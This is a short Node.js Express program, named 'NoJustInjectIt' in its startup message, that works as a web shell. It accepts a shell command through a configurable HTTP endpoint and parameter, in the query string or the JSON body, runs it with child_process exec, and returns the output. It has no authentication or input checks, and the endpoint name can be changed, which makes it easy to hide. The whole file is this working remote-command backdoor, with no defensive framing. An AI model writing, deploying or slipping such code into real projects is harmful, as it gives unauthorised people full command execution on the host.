const express = require("express");
const { exec } = require("child_process");

const app = express();
app.use(express.json());

const args = process.argv.slice(2);
let port = 3000;
let endpoint = "run";
let paramName = "cmd";  

for (let i = 0; i < args.length; i++) {
    if (args[i] === "-p" || args[i] === "--port") {
        port = parseInt(args[i + 1], 10);
        i++;
    } else if (args[i] === "-e" || args[i] === "--endpoint") {
        endpoint = args[i + 1];
        i++;
    } else if (args[i] === "-P" || args[i] === "--param") {
        paramName = args[i + 1];
        i++;
    }
}

const runCommand = (command, res) => {
    if (!command) {
        return res.status(400).send(`Missing '${paramName}' parameter`);
    }
    exec(command, (error, stdout, stderr) => {
        if (error) {
            res.send(`Error: ${error.message}`);
        } else if (stderr) {
            res.send(`stderr: ${stderr}`);
        } else {
            res.send(stdout || "Command executed successfully (no output)");
        }
    });
};

app.get(`/${endpoint}`, (req, res) => {
    const command = req.query[paramName];
    runCommand(command, res);
});

app.post(`/${endpoint}`, (req, res) => {
    const command = req.body[paramName];
    runCommand(command, res);
});

app.listen(port, () => {
    console.log(`NoJustInjectIt running on port ${port}`);
});
